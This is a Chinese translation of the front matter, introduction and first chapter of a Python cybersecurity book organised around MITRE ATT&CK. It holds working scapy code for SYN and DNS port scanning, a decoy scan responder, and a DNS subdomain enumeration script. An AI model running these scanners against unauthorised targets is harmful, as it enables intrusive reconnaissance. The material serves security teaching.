

# 面向网络安全的PYTHON®

利用Python进行网络攻击与防御

Howard E. Poston III

WILEY

版权所有 © 2022 John Wiley & Sons, Inc. 保留所有权利。
由John Wiley & Sons, Inc.出版，地址：新泽西州霍博肯市。
加拿大同步出版。

978-1-119-85064-9
978-1-119-85070-0 (电子书)
978-1-119-85065-6 (电子书)

未经出版商事先书面许可，或未经向版权结算中心（地址：马萨诸塞州丹弗斯市罗斯伍德大道222号，邮编01923，电话：(978) 750-8400，传真：(978) 750-4470，或网站：www.ccopyright.com）支付适当费用获得授权，不得以任何形式或任何方式（电子、机械、影印、录音、扫描或其他方式）复制、存储于检索系统或传播本出版物的任何部分，但1976年美国版权法第107条或第108条允许的情况除外。向出版商请求许可应致函权限部门，地址：John Wiley & Sons, Inc., 111 River Street, Hoboken, NJ 07030，电话：(201) 748-6011，传真：(201) 748-6008，或在线访问：http://www.wiley.com/go/permission。

**责任限制/免责声明：** 出版商和作者对本作品内容的准确性或完整性不作任何陈述或保证，并明确否认所有保证，包括但不限于对特定用途适用性的保证。销售或宣传材料不得创建或扩展任何保证。本书所含的建议和策略可能不适用于所有情况。本书的销售基于出版商不提供法律、会计或其他专业服务的理解。如需专业协助，应寻求合格专业人士的服务。出版商和作者均不对由此产生的损害负责。本书中提及任何组织或网站作为引用和/或进一步信息的潜在来源，并不意味着作者或出版商认可该组织或网站可能提供的信息或其可能提出的建议。此外，读者应注意，本书中列出的互联网网站在本书撰写至阅读期间可能已更改或消失。

有关我们其他产品和服务的一般信息或技术支持，请在美国境内致电 (800) 762-2974，美国境外致电 (317) 572-3993 或传真 (317) 572-4002 联系我们的客户服务部。

Wiley还以多种电子格式出版其书籍。印刷版中的某些内容可能无法以电子格式获取。有关Wiley产品的更多信息，请访问我们的网站 www.wiley.com。

**美国国会图书馆控制号：** 2021951037

**商标：** WILEY和Wiley标志是John Wiley & Sons, Inc.和/或其关联公司在美国和其他国家的商标或注册商标，未经书面许可不得使用。Python是Python Software Foundation的注册商标。所有其他商标均为其各自所有者的财产。John Wiley & Sons, Inc.与本书中提及的任何产品或供应商无关。

封面图片：© Alexander/Adobe Stock
封面设计：Wiley/Michael E. Trent

献给Rachel

## 关于作者

**Howard E. Poston III** 是一位专注于区块链和网络安全的自由顾问和内容创作者。他开发并教授了十多门探索和解释网络安全各个方面的课程，并在不同平台上撰写了数百篇关于该主题的文章。Howard Poston还是多篇关于安全主题的学术论文的作者，并在国际安全会议上就区块链和网络安全发表过演讲。

## 致谢

感谢我的技术编辑Ben Heruska以及Wiley出色的团队，没有他们，这本书不可能完成。

## 关于技术编辑

**Benjamin Heruska** 是美国空军的一名军官和计算机工程师，他于2008年加入空军。他在广泛的计算学科领域拥有丰富的军事工程经验，包括嵌入式射频系统开发、IT和网络安全工具开发、软件开发、漏洞分析、网络安全事件响应、大数据工程与分析、ICAM开发以及技术领导。

## 内容概览

- **引言** xvii
- **第1章** 实现Pre-ATT&CK目标 1
- **第2章** 获取初始访问 19
- **第3章** 实现代码执行 39
- **第4章** 维持持久化 55
- **第5章** 执行权限提升 77
- **第6章** 规避防御 89
- **第7章** 获取凭证 105
- **第8章** 执行发现 125
- **第9章** 横向移动 141
- **第10章** 收集情报 157
- **第11章** 实施命令与控制 169
- **第12章** 数据渗出 183
- **第13章** 造成影响 199
- **索引** 213

## 目录

引言

xvii

### 第1章 实现Pre-ATT&CK目标

1

- 主动扫描

2

- 使用scapy扫描网络

2

- 在scapy中实现SYN扫描

4

- 在scapy中执行DNS扫描

5

- 运行代码

5

- 防御者的网络扫描

6

- 使用scapy监控流量

7

- 构建欺骗性响应

8

- 运行代码

9

- 搜索开放技术数据库

9

- 攻击性DNS探索

10

- 搜索DNS记录

11

- 执行DNS查询

12

- 反向DNS查询

12

- 运行代码

13

- 防御者的DNS探索

13

- 处理DNS请求

15

- 构建DNS响应

15

- 运行代码

16

- 总结

17

- 建议练习

17

### 第2章 获取初始访问

19

- 有效账户

20

- 发现默认账户

20

- 访问默认凭证列表

21

- 在Python中启动SSH连接

22

- 在Python中执行Telnet查询

23

- 运行代码

24

- 防御者的账户监控

24

- Windows事件日志简介

25

- 在Python中访问事件日志

28

- 检测登录失败尝试

28

- 识别对默认账户的未授权访问

30

- 运行代码

30

- 通过可移动介质复制

31

- 利用自动运行

31

- 将Python脚本转换为Windows可执行文件

32

- 生成自动运行文件

33

- 设置可移动介质

34

- 运行代码

34

- 检测自动运行脚本

34

- 识别可移动驱动器

35

- 查找自动运行脚本

36

- 检测自动运行进程

36

- 运行代码

36

- 总结

37

- 建议练习

37

### 第3章 实现代码执行

39

- Windows管理规范

40

- 使用WMI执行代码

40

- 使用WMI创建进程

41

- 使用PowerShell启动进程

41

- 运行代码

42

- 防御者的WMI事件监控

42

- Windows事件日志中的WMI

43

- 在Python中访问WMI事件日志

45

- 处理事件日志XML数据

45

- 运行代码

46

- 计划任务/作业

47

- 调度恶意任务

47

- 检查计划任务

48

- 调度恶意任务

48

- 运行代码

49

- 防御者的任务调度

50

- 查询计划任务

51

- 识别可疑任务

52

- 运行代码

52

- 总结

53

- 建议练习

53

### 第4章 维持持久化

55

- 启动或登录自动启动执行

56

- 利用注册表自动运行

56

- Windows注册表和自动运行键

57

- 使用Python修改自动运行键

60

- 运行代码

61

- 防御者的注册表监控

62

- 查询Windows注册表键

63

- 搜索HKU蜂巢

64

- 运行代码

64

- 劫持执行流

65

- 修改Windows路径

65

- 访问Windows路径

66

- 修改路径

67

- 运行代码

68

- 防御者的路径管理

69

- 通过时间戳检测路径修改

69

- 启用审计事件

71

- 监控审计日志

73

- 运行代码

75

- 总结

76

- 建议练习

76

### 第5章 执行权限提升

77

- 启动或登录初始化脚本

78

- 创建恶意登录脚本

78

- 使用登录脚本实现权限提升

79

- 创建登录脚本

79

- 运行代码

79

- 搜索登录脚本

80

- 识别自动运行键

81

- 运行代码

81

- 劫持执行流

81

- 注入恶意Python库

82

- Python如何查找库

82

- 创建Python库

83

- 运行代码

83

- 检测可疑Python库

83

- 识别导入

85

- 检测重复项

85

- 运行代码

86

- 总结

86

- 建议练习

87

## 目录

## 第6章 规避防御

### 削弱防御
- 禁用防病毒软件
- 禁用防病毒软件自动运行
- 终止进程
- 创建诱饵防病毒进程
- 捕获信号
- 运行代码

### 隐藏痕迹
- 在备用数据流中隐藏文件
- 探索备用数据流
- Python中的备用数据流
- 运行代码
- 检测备用数据流
- 使用Python遍历目录
- 使用PowerShell检测备用数据流
- 解析PowerShell输出
- 运行代码

## 总结
## 建议练习

## 第7章 获取凭据

### 从密码存储中获取凭据
- 从Web浏览器转储凭据
- 访问Chrome主密钥
- 查询Chrome登录数据库
- 解析输出并解密密码
- 运行代码
- 监控Chrome密码
- 启用文件审计
- 检测本地状态访问尝试
- 运行代码

### 网络嗅探
- 使用scapy嗅探密码
- 基于端口的协议识别
- 嗅探FTP密码
- 提取SMTP密码
- 跟踪Telnet认证状态
- 运行代码

### 创建欺骗性网络连接
- 创建诱饵连接
- 运行代码

## 总结
## 建议练习

## 第8章 执行发现

### 账户发现
- 收集用户账户数据
- 识别管理员账户
- 收集用户账户信息
- 访问Windows密码策略
- 运行代码
- 监控用户账户
- 监控最后登录时间
- 监控管理员登录尝试
- 运行代码

### 文件和目录发现
- 识别有价值的文件和文件夹
- 用于数据发现的正则表达式
- 解析不同的文件格式
- 运行代码
- 创建蜜罐文件和文件夹
- 监控诱饵内容
- 创建诱饵内容
- 运行代码

## 总结
## 建议练习

## 第9章 横向移动

### 远程服务
- 利用Windows管理共享
- 启用对管理共享的完全访问
- 通过管理共享传输文件
- 在管理共享上执行命令
- 运行代码
- 防御者的管理共享管理
- 监控文件操作
- 检测认证尝试
- 运行代码

### 使用替代认证材料
- 收集Web会话Cookie
- 访问Web会话Cookie
- 运行代码
- 创建欺骗性Web会话Cookie
- 创建诱饵Cookie
- 监控诱饵Cookie使用情况
- 运行代码

## 总结
## 建议练习

## 第10章 收集情报

### 剪贴板数据
- 从剪贴板收集数据
- 访问Windows剪贴板
- 替换剪贴板数据
- 运行代码
- 防御者的剪贴板管理
- 监控剪贴板
- 处理剪贴板消息
- 识别剪贴板所有者
- 运行代码

### 电子邮件收集
- 收集本地电子邮件数据
- 访问本地电子邮件缓存
- 运行代码
- 防范电子邮件收集
- 识别电子邮件缓存
- 搜索存档文件
- 运行代码

## 总结
## 建议练习

## 第11章 实现命令与控制

### 加密通道
- 通过加密通道进行命令与控制
- 加密通道客户端
- 加密通道服务器
- 运行代码
- 检测加密C2通道
- 执行熵计算
- 检测加密流量
- 运行代码

### 协议隧道
- 通过协议隧道进行命令与控制
- 协议隧道客户端
- 协议隧道服务器
- 运行代码
- 检测协议隧道
- 提取字段数据
- 识别编码数据
- 运行代码

## 总结
## 建议练习

## 第12章 数据渗出

### 替代协议
- 通过替代协议进行数据渗出
- 替代协议客户端
- 替代协议服务器
- 运行代码
- 检测替代协议
- 检测嵌入数据
- 运行代码

### 非应用层协议
- 通过非应用层协议进行数据渗出
- 非应用层客户端
- 非应用层服务器
- 运行代码
- 检测非应用层渗出
- 识别异常类型和代码值
- 运行代码

## 总结
## 建议练习

## 第13章 实现影响

### 为影响加密数据
- 为影响加密数据
- 识别要加密的文件
- 加密和解密文件
- 运行代码
- 检测文件加密
- 查找感兴趣的文件
- 计算文件熵
- 运行代码

### 账户访问移除
- 移除用户账户访问权限
- 更改Windows密码
- 更改Linux密码
- 运行代码
- 检测账户访问移除
- 检测Windows中的密码更改
- 检测Linux中的密码更改
- 运行代码

## 总结
## 建议练习

## 索引

# 引言

本书主要介绍如何将Python用于网络安全。在深入探讨之前，我们先花点时间谈谈“为什么”要用Python进行网络安全。

一个好的起点是回答“为什么使用自动化？”这个问题。如果你已经在网络安全领域工作，你可能知道自动化是你的得力助手。

如果你刚进入这个领域，可以想想，要阻止你那些不太懂技术的亲戚或朋友在手机上安装恶意软件或点击钓鱼邮件有多难。现在，将这种情况放大到成百上千人。再加上攻击者实际上有动机针对你的组织，一次成功的攻击就可能给公司造成数百万美元的损失。管理网络风险包括防止恶意软件感染、检测和修复持续的攻击、确保遵守公司安全策略等等。自动化通过帮助你处理其中一些事务，成为你的得力助手。

那么，既然自动化在网络安全中是必要的，为什么选择Python呢？Python有几个特点使其成为一个不错的选择，包括以下几点：

- **它很流行：** 你很可能已经了解一些Python。学习一种你已经知道的语言的新用法，比从头学习一门新语言要容易得多。2021年，Python在TIOBE指数（https://www.tiobe.com/tiobe-index/）上排名第二，并且正在迅速超越C语言。
- **它很简单：** 对于那些不了解Python的人来说，它学起来相当快且容易。这对于学习和快速编写程序都很有帮助。
- **它很强大：** Python有许多强大的库，可以轻松导入到你的代码中。如果你想处理任何网络流量，使用scapy比从头开始尝试要容易得多。

# 本书的组织结构

本书是基于MITRE ATT&CK框架组织的。MITRE ATT&CK框架是由MITRE公司开发的一个工具，旨在帮助理解网络攻击的工作原理。它将网络攻击的生命周期分解为攻击者在实现最终目标过程中可能需要达成的子目标。对于每一个子目标，MITRE ATT&CK都描述了多种实现方法。

# 战术与技术

MITRE ATT&CK框架是一个层次结构。在这个层次结构的顶层是MITRE *战术*，它们描述了攻击者在网络攻击期间可能想要实现的目标。这些战术包括：

- 侦察
- 资源开发
- 初始访问
- 执行
- 持久化
- 权限提升
- 防御规避
- 凭据访问
- 发现
- 横向移动
- 收集
- 命令与控制
- 数据渗出
- 影响

对于这些战术中的每一个，MITRE ATT&CK都概述了几种技术和子技术，描述了实现这些目标的具体方法。例如，攻击者可以使用暴力破解（https://attack.mitre.org/tactics/TA0006/）或网络嗅探（https://attack.mitre.org/techniques/T1110/）来实现凭据访问（https://attack.mitre.org/）。

## 为何选择 MITRE ATT&CK？

本书的目标是展示如何运用 Python 来应对网络安全用例。为此，拥有一个清晰的框架来概述不同的攻防网络安全任务会很有帮助。

MITRE ATT&CK 通过其战术和技术的层级结构提供了这样的框架，该结构描述了网络攻击的各种目标以及如何实现它们。本书从 MITRE ATT&CK 的每个战术中提取攻击技术，并演示如何使用 Python 实现这些技术以及相应的防御措施。

除了这种结构之外，MITRE ATT&CK 之所以有用，还因为它提供了丰富的额外资源和扩展空间。每项技术都包含关于攻击如何运作以及如何防御的深入信息。MITRE ATT&CK 还描述了本书未涵盖的数百种技术，为将 Python 应用于新的用例提供了众多机会。

## 你需要的工具

本书旨在演示如何使用 Python 解决各种用例。如果你没有打开 Python 并运行代码，那么你就做错了。

## 设置 Python

本书附带的代码示例是为 Python 3.9 版本编写的。如果你使用的是更早版本的 Python，或者如果你在阅读本书时，Python 已经发展到破坏向后兼容性的程度，那么这些代码示例可能对你不适用。

要下载最新版本的 Python，我们建议访问 https://www.python.org/downloads/。从那里，你可以下载并安装适合你系统的版本。同时，安装 pip 并确保 Python 3 是系统上的默认 Python，方法是移除 Python 2.X、安装像 python-is-python3 这样的包，或者为 python 和 pip 命令创建别名。

## 简介

本书包含的大部分示例代码都可以在 Windows 或 *nix 系统上运行。然而，一些示例确实包含特定平台的功能，例如访问 Windows 日志文件。在这些情况下，如果你没有安装必要操作系统的计算机，我们建议使用虚拟机，例如 VirtualBox (https://www.virtualbox.org/wiki/Downloads) 或 VMware Workstation (https://www.vmware.com/products/workstation-player.html)。

## 访问代码示例

本书的每一章将至少包含四个 Python 代码文件。根据练习的不同，可能还会包含额外的代码或文件。

这些代码示例可在 https://www.wiley.com/go/pythonforcybersecurity 的 Download Code 标签页获取。代码示例以章节编号标记的 ZIP 文件形式提供。在开始一章之前，请下载相应的文件并解压其内容。

这些代码示例可能会随着时间的推移而更新，以保持与当前 Python 版本、库和操作系统内部结构（例如 Windows 如何组织其注册表和事件日志）的兼容性。如果发生这种情况，可下载的代码示例可能与文本中的示例代码不完全匹配。

## 安装包

Python 在网络安全领域的主要优势之一是它提供了广泛的库。本书包含的许多代码示例都需要核心 Python 发行版中未附带的包。

从 https://www.wiley.com/go/pythonforcybersecurity 的 Download Code 标签页，下载本章的 ZIP 文件。其中包含一个名为 requirements.txt 的文件，列出了本书中使用的 Python 库。

要安装这些包，请在保存此文件的目录中运行命令 `python -m pip install -r requirements.txt`。如果命令成功完成，那么所有必需的包都将下载并安装到你的计算机上。

## 从这里开始

Python 是一种流行、易于使用且功能强大的编程语言，使其成为网络安全自动化的理想选择。本书演示了如何将 Python 应用于 MITRE ATT&CK 框架中的各种攻防网络安全用例。

本书旨在具有互动性，每章都包含代码示例。在进入下一章之前，请确保在你的计算机上安装了 Python 和所需的 Python 库。

# 第 1 章

## 实现 Pre-ATT&CK 目标

最初，MITRE Pre-ATT&CK 是 MITRE ATT&CK 框架中的一个独立矩阵。它详细描述了攻击者在尝试获得对目标环境的初始访问之前可能采取的各种步骤。
2020 年 10 月，MITRE 重组了 ATT&CK 框架，并将 MITRE Pre-ATT&CK 压缩为 ATT&CK 矩阵的两个*战术*。新版本将 Pre-ATT&CK 分为侦察和资源开发，如图 1.1 所示。

![](img/975d8ca5deab1803e374b8e58d3ffddc_22_0.png)

在本章中，我们将重点关注 MITRE Pre-ATT&CK 的侦察战术。原因是，虽然资源开发可以自动化，但细节可能差异很大，并且攻击的这一阶段对防御者不可见。例如，Python 可用于实现用于网络钓鱼的域名生成算法 (DGA) 或自动化基于 Web 的服务的部署，但这些仅适用于某些类型的攻击，并且可以很容易地用其他方式实现。

另一方面，侦察可以从自动化中显著受益。此外，Python 包含几个有助于自动化侦察的包，例如 scapy 和各种 DNS 库。

MITRE Pre-ATT&CK 框架包含 10 种侦察技术。在这里，我们将探讨如何将 Python 用于主动扫描和搜索开放技术数据库技术。

本章的代码示例存档可在 https://www.wiley.com/go/pythonforcybersecurity 的 Download Code 标签页找到，包含以下示例代码文件：

- PortScan.py
- HoneyScan.py
- DNSExploration.py
- HoneyResolver.py

### 主动扫描

网络侦察可以通过主动或被动方式进行。主动侦察涉及与目标环境交互，而被动侦察可以涉及窃听流量或利用公开可用的信息源。

顾名思义，MITRE ATT&CK 中的主动扫描技术是主动侦察的一个例子。它涉及对目标执行端口或漏洞扫描，以确定哪些 IP 地址是活动的、它们正在运行哪些服务、可能存在哪些漏洞以及类似的情报。

#### 使用 scapy 扫描网络

Nmap 是最常用的端口扫描工具。它实现了几种不同类型的扫描，可用于检测操作系统和服务的版本，以及执行自定义漏洞扫描。

在本节中，我们将实现几个简单的扫描：

- **SYN 扫描：** SYN 扫描向端口发送一个 TCP SYN 数据包，并寻找 SYN/ACK 数据包作为响应。
- **DNS 扫描：** DNS 扫描测试目标系统上是否运行 DNS 服务器。

为了实现这些扫描，我们将使用 Python 中的 scapy 库。scapy 使得在网络上创建和发送自定义数据包以及嗅探网络流量以获取响应变得容易。

```
PortScan.py

from scapy.all import *
import ipaddress

ports = [25,80,53,443,445,8080,8443]

def SynScan(host):
    ans,unans = sr(
        IP(dst=host)/
        TCP(sport=33333,dport=ports,flags="S")
        ,timeout=2,verbose=0)
    print("Open ports at %s:" % host)
    for (s,r,) in ans:
        if s[TCP].dport == r[TCP].sport and r[TCP].flags=="SA":
            print(s[TCP].dport)

def DNSScan(host):
    ans,unans = sr(
        IP(dst=host)/
        UDP(dport=53)/
        DNS(rd=1,qd=DNSQR(qname="google.com"))
        ,timeout=2,verbose=0)
    if ans and ans[UDP]:
        print("DNS Server at %s"%host)

host = input("Enter IP Address: ")
try:
    ipaddress.ip_address(host)
except:
    print("Invalid address")
    exit(-1)

SynScan(host)
DNSScan(host)
```

代码文件 `PortScan.py` 使用 scapy 实现了一个简单的 SYN 和 DNS 扫描。如文件顶部所示，该代码扫描一些常用端口以查找监听服务，包括 25、80、53、443、445、8080 和 8443。

#### 在 scapy 中实现 SYN 扫描

首先，看一下代码中的 SynScan 函数。如图 1.2 所示，SYN 扫描会发送一个 SYN 数据包，并寻找 SYN/ACK 响应。SYN/ACK 表示端口开放，而 RST/ACK 或在两秒超时内没有响应则表示端口关闭。

| 序号 | 时间 | 源地址 | 目标地址 | 协议 | 长度 | 目标端口 | 信息 |
|---|---|---|---|---|---|---|---|
| 1 | 0.000000 | 192.168.1.209 | 192.168.1.209 | TCP | 48 | 445 | 46860 → 445 [SYN] Seq=0 Win=1024 Len=0 MSS=1460 |
| 2 | 0.000149 | 192.168.1.209 | 192.168.1.209 | TCP | 48 | 46860 | 445 → 46860 [SYN, ACK] Seq=0 Ack=1 Win=64240 Len=0 MSS=65495 |
| 3 | 0.000214 | 192.168.1.209 | 192.168.1.209 | TCP | 44 | 445 | 46860 → 445 [RST] Seq=1 Win=0 Len=0 |
| 4 | 0.000642 | 192.168.1.209 | 192.168.1.209 | TCP | 48 | 80 | 46860 → 80 [SYN] Seq=0 Win=1024 Len=0 MSS=1460 |
| 5 | 0.000729 | 192.168.1.209 | 192.168.1.209 | TCP | 44 | 46860 | 80 → 46860 [RST, ACK] Seq=1 Ack=1 Win=0 Len=0 |

**图 1.2：** Wireshark 中的 SYN 扫描

scapy 将数据包分解为多个层，并可以轻松访问每一层的各个字段。在 scapy 中实现 SYN 扫描需要在 IP 和 TCP 层设置值。必要的值包括：

- **目标 IP 地址：** 设置为目标系统的 IP 地址。
- **源端口：** scapy 默认使用端口 20，但最好设置一个较高的临时端口值。
- **目标端口：** scapy 允许传递一个端口列表，并为每个端口创建一个数据包。
- **TCP 标志：** SYN 扫描需要设置 SYN 标志。

这可以通过命令 `IP(dst=host)/TCP(dport=ports, flags="S")` 来实现。scapy 中的层被指定为类，所需的值作为参数传递。数据包中未由用户指定的任何字段都由 scapy 自动设置。

构建 SYN 数据包后，SynScan 函数使用 `sr` 函数发送它。这里，`sr` 代表发送/接收，意味着它将传输 SYN 数据包并监控任何响应。已应答的 SYN 扫描数据包存储在 `ans` 中，而未应答的则存储在 `unans` 中。

SynScan 中的 `sr` 函数超时时间为两秒。时间过后或连接以其他方式关闭后，它会解包 `ans` 的内容，以寻找指示端口开放的响应。

在 `ans` 中，SynScan 查看 `s` 和 `r`，它们分别是它发送的 SYN 数据包和它收到的响应。通过命令 `s[TCP].dport`，代码访问它发出的 SYN 数据包的 TCP 层，并提取目标端口与收到的数据包的源端口进行比较。如果它们匹配，并且收到的数据包设置了 SYN/ACK 标志，则该端口被标记为开放。

#### 在 scapy 中执行 DNS 扫描

在 scapy 中实现 SYN 扫描和 DNS 扫描的唯一区别在于代码发送的数据包的结构。SYN 扫描在 TCP 层执行，而 DNS 查询通常通过 UDP 发送，并包含一个 DNS 层。

scapy 为未使用的字段设置默认值的能力意味着在 DNS 请求包中只需要显式设置几个值：

- **目标 IP 地址：** 目标系统的 IP 地址。
- **UDP 端口号：** 设置为 53，这是 DNS 的默认端口。
- **期望递归 (rd)：** 将其设置为 1。
- **查询：** 一个包含所需域名 (qname) 的 DNSQR 结构。

这些都可以组合在命令 `IP(sport=33333,dst=host)/UDP(dport=53)/DNS(rd=1,qd=DNSQR(qname="google.com"))` 中。

DNSScan 函数也使用 scapy 的 sr 函数发送数据包并寻找响应。但是，其检查响应的代码比 SYN 扫描更简单。只有当系统运行 DNS 服务器时，查询才会收到响应。如果 `ans` 变量不为空，则扫描器已识别出一个 DNS 服务器。

##### 运行代码

实现 SYNScan 和 DNSScan 函数后，剩下的就是主函数和运行代码。PortScan.py 使用 Python 的 input 函数从用户请求一个 IP 地址，并使用 ipaddress Python 库中的 ip_address 函数测试其有效性。

如果 IP 地址有效，则代码调用 SYNScan 和 DNSScan 函数以产生以下输出。代码必须以管理员/root 权限运行。

```
>python PortScan.py
Enter IP Address: 8.8.8.8
Open ports at 8.8.8.8:
53
443
DNS Server at 8.8.8.8
```

在前面的示例中，IP 地址指向 Google 的 DNS 服务器。它运行 DNS 服务器（端口 53）和 Web 服务器（端口 443）是有道理的。

现在，尝试使用无效的 IP 地址运行代码。

```
>python PortScan.py
Enter IP Address: 8.8.8.257
Invalid address
```

此示例输出显示了如果代码接收到无效的 IP 地址会发生什么。每个 IPv4 八位字节的有效范围是 0-255。在这种情况下，`ip_address` 函数拒绝用户的输入，并打印错误消息。

### 防御者的网络扫描

在上一节中，我们讨论了如何将 Python 和 scapy 用于进攻性的网络侦察。这些相同的工具也可以用于防御，以误导攻击者。

在本练习中，我们将研究如何让关闭的端口对攻击者看起来是开放的，以及让开放的端口对攻击者看起来是关闭的。以下代码示例来自本章下载文件中的代码文件 HoneyScan.py：

```python
HoneyScan.py

from scapy.all import *

ip = "172.26.32.1"
ports = [53,80]
honeys = [8080,8443]

blocked = []

def analyzePackets(p):
    global blocked
    if p.haslayer(IP):
        response = Ether(src=p[Ether].dst,dst=p[Ether].src)/\
            IP(src=p[IP].dst,dst=p[IP].src)/\
            TCP(sport=p[TCP].dport,dport=p[TCP].sport,ack=p[TCP].seq+1)
        source = p[IP].src
    else:
        response = Ether(src=p[Ether].dst,dst=p[Ether].src)/\
            IPv6(src=p[IPv6].dst,dst=p[IPv6].src)/\
            TCP(sport=p[TCP].dport,dport=p[TCP].sport,ack=p[TCP].seq+1)
        source = p[IPv6].src
    if p[TCP].flags != "S":
        return
    port = p[TCP].dport
    if source in blocked:
        if port in ports:
            response[TCP].flags = "RA"
            print("Sending reset")
        elif port in honeys:
            response[TCP].flags = "SA"
        else:
            return
        sendp(response, verbose=False)
    else:
        if port not in ports:
            blocked += [source]
            if port in honeys:
                response[TCP].flags = "SA"
                sendp(response, verbose=False)

f = "dst host "+ip+" and tcp"
sniff(filter=f, prn=analyzePackets)
```

HoneyScan 的目标是击败前一个示例中的 SYNScan 函数。其假设是合法用户将知道哪些端口当前正在运行服务（列在 ports 中），因此任何尝试连接到不同端口的人都可能是恶意的（并将被列在 blocked 中）。作为对来自被阻止 IP 地址到有效端口的 SYN 数据包的响应，HoneyScan 将发送一个 RST 数据包，表示该端口“关闭”。代码还包括一个 honeys 端口列表，它希望攻击者错误地认为这些端口是开放的。作为对这些端口之一的请求的响应，代码将发送一个 SYN/ACK 数据包。这可以用来迷惑攻击者，或者到这些端口的流量可以被转发到蜜罐，蜜罐可以发送欺骗性响应。

在某些情况下，目标系统可能发送一个响应，而 HoneyScan 发送另一个响应，这可能会产生竞争条件。解决这个问题的最佳方法是在像防火墙或入侵防御系统 (IPS) 这样的在线系统上运行 HoneyScan。这允许系统丢弃目标系统为 honeys 列表中的端口生成的数据包，以及为 blocked 列表中的 IP 地址的 ports 列表中的端口生成的数据包。

#### 使用 scapy 监控流量

为了知道何时发送欺骗性响应，代码需要能够监控网络流量。为此，它使用了 scapy 的 sniff 函数。

sniff 监控网络接口上的流量，并根据过滤器对其进行测试。scapy 的过滤器使用 Berkeley 数据包过滤器 (BPF) 语法定义。在前面的代码示例中，过滤器定义为 "dst host "+ip+" and tcp"。这告诉代码寻找具有特定目标 IP 地址（存储在 ip 中）且包含 TCP 层的流量。

`sniff`函数的`prn`参数用于指定如何处理匹配过滤器的数据包。在本例中，将`prn`设置为`analyzePackets`会将所有匹配的数据包传递给`analyzePackets`函数。

#### 构建欺骗性响应

HoneyScan的目标是构建欺骗性响应以误导端口扫描器。根据扫描目标（有效开放端口或伪造端口）的不同，这些响应的细节可能有所差异；但欺骗性响应的整体结构始终保持一致。伪造的SYN/ACK或RST数据包仅在TCP标志位上有所不同。

在scapy中构建响应数据包比构建查询数据包更复杂，因为需要匹配客户端期望的特定字段。这包括以下方面：

- **MAC地址：** 此代码在以太网层构建数据包。响应数据包的源MAC地址应为请求数据包的目标MAC地址，反之亦然。
- **IP地址：** 与MAC地址类似，响应数据包中的源和目标IP地址也应互换。
- **端口：** 源端口和目标端口同样需要反转。
- **ACK编号：** TCP使用序列号和确认号来帮助系统跟踪对话进度。响应数据包中的ACK编号应比请求数据包中的SEQ编号大1。

构建响应的复杂性还在于请求可能使用IPv4或IPv6。scapy的`hasLayer`函数可用于检测是否存在这些层，然后相应地构建响应。

```python
response = Ether(src=p[Ether].dst,dst=p[Ether].src)/\
    IP(src=p[IP].dst,dst=p[IP].src)/\
    TCP(sport=p[TCP].dport,dport=p[TCP].sport,ack=p[TCP].seq+1)
```

前面的代码片段展示了构建IPv4版本响应数据包的过程。每一层都从请求（命名为`p`）中提取值，并用它们设置响应中对应的值。

响应数据包基本构建完成后，剩下的就是将TCP标志设置为SYN/ACK或RST/ACK。代码测试三种情况：

- 来自被阻止源地址到有效端口的流量，触发RST/ACK响应。
- 到蜜罐端口的流量，触发SYN/ACK响应。
- 到`ports`列表中不存在端口的流量，会将源地址加入阻止列表，也可能触发SYN/ACK响应。

如果需要响应，通过设置`response[TCP].flags`的值来设置TCP标志位。然后使用scapy的`sendp`函数将数据包发送给客户端，该函数在第二层发送流量。

##### 运行代码

HoneyScan旨在击败PortScan的扫描功能。在特定系统上运行PortScan而不启用HoneyScan可能会产生以下结果：

```
>python PortScan.py
Enter IP Address: 192.168.1.209
Open ports at 192.168.1.209:
```

如图所示，目标系统未运行PortScan正在查找的任何服务。在HoneyScan中更新`ip`值后，执行HoneyScan并再次运行PortScan会产生此输出：

```
>python PortScan.py
Enter IP Address: 192.168.1.209
Open ports at 192.168.1.209:
8080
8443
```

现在，PortScan检测到8080和8443端口开放，这两个端口列在变量`honey`中。从这里开始，防御者可以实施蜜罐，并将任何未来到该端口的流量转发到蜜罐。

如果此示例代码能够丢弃来自目标计算机的合法数据包，效果将最佳。这是因为计算机会为关闭的端口发送RST，为开放的端口发送SYN/ACK。

HoneyScan的当前实现正在竞速使其数据包首先到达，从而在客户端视角成为"合法"响应。实施数据包过滤可以让HoneyScan成为客户端请求的唯一响应者。

### 搜索开放技术数据库

与上一节讨论的主动扫描技术不同，MITRE ATT&CK的搜索开放技术数据库技术是一种被动侦察形式。它利用公共互联网上大量免费提供的有价值情报。

网站、Web应用程序和其他面向互联网的服务和资源都是为了使用而设计的。虽然其中一些是为私人受众设计的，但许多都在试图接触尽可能多的人（想想电子商务）。

为了使用这些资源，人们需要能够找到它们，这意味着它们需要以某种方式公开注册。其中一个公共注册表是域名系统（DNS），它充当"互联网的电话簿"。DNS将域名（如dns.google.com）映射到IP地址（如8.8.8.8）。这很有用，因为它允许人们输入容易记住的域名来使用特定服务，而这些域名可以转换为计算机使用的IP地址。对于希望了解更多关于其目标环境信息的黑客来说，这也很有用。

### 攻击性DNS探索

DNS可以成为有关组织系统及其用途的丰富信息来源。通常，DNS条目的命名方式暗示了特定机器的用途，如mail.example.com。分析这些条目可以深入了解组织的网络架构，而无需进行侵入性且高度可见的端口扫描。

```python
# DNSExploration.py
import dns
import dns.resolver
import socket

domains = {}
subs = "dns_search.txt"
res = dns.resolver.Resolver()
res.nameservers = ["8.8.8.8"]
res.port = 53
domain = "google.com"
nums = True

def ReverseDNS(ip):
    try:
        result = socket.gethostbyaddr(ip)
        return [result[0]]+result[1]
    except socket.herror:
        return []

def DNSRequest(domain):
    ips = []
    try:
        result = res.resolve(domain)
        if result:
            addresses = [a.to_text() for a in result]
            if domain in domains:
                domains[domain] = list(set(domains[domain]+addresses))
            else:
                domains[domain] = addresses
            for a in addresses:
                rd = ReverseDNS(a)
                for d in rd:
                    if d not in domains:
                        domains[d] = [a]
                        DNSRequest(d)
                    else:
                        domains[d] = [a]
    except (dns.resolver.NXDOMAIN, dns.exception.Timeout):
        return []
    return ips

def HostSearch(domain, dictionary, nums):
    successes = []
    for word in dictionary:
        d = word+"."+domain
        DNSRequest(d)
        if nums:
            for i in range(0,10):
                s = word+str(i)+"."+domain
                DNSRequest(s)

dictionary = []
with open(subs,"r") as f:
    dictionary = f.read().splitlines()

HostSearch(domain,dictionary,nums)

for domain in domains:
    print("%s: %s" % (domain, domains[domain]))
```

代码文件`DNSExploration.py`演示了使用DNS进行侦察。通过对域上的常见主机进行DNS查询，它可以识别目标组织基础设施的一些用途。

#### 搜索DNS记录

